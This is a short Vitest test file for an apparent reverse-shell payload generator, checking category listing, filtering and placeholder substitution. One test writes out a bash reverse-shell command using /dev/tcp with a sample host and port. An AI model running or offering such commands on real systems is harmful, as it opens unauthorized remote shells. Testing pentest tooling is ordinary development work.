import { describe, expect, it } from 'vitest'
import { getAllCategories, getPayloadsByCategory, generatePayload } from './reverseShellGenerator'

describe('reverseShellGenerator accessors', () => {
  it('returns sorted payload categories', () => {
    const categories = getAllCategories()
    expect(categories.length).toBeGreaterThan(0)
    expect([...categories]).toEqual([...categories].sort())
  })

  it('filters payloads by category', () => {
    const category = getAllCategories()[0]
    const groups = getPayloadsByCategory(category)
    expect(groups.length).toBeGreaterThan(0)
    groups.forEach(([, group]) => {
      expect(group.category).toBe(category)
      expect(group.payloads.length).toBeGreaterThan(0)
    })
  })

  it('fills placeholders into a template', () => {
    expect(generatePayload('bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1', '10.0.0.5', '4444')).toBe(
      'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'
    )
  })

  it('returns the template untouched without host or port', () => {
    expect(generatePayload('curl {LHOST}', '', '')).toBe('curl {LHOST}')
  })
})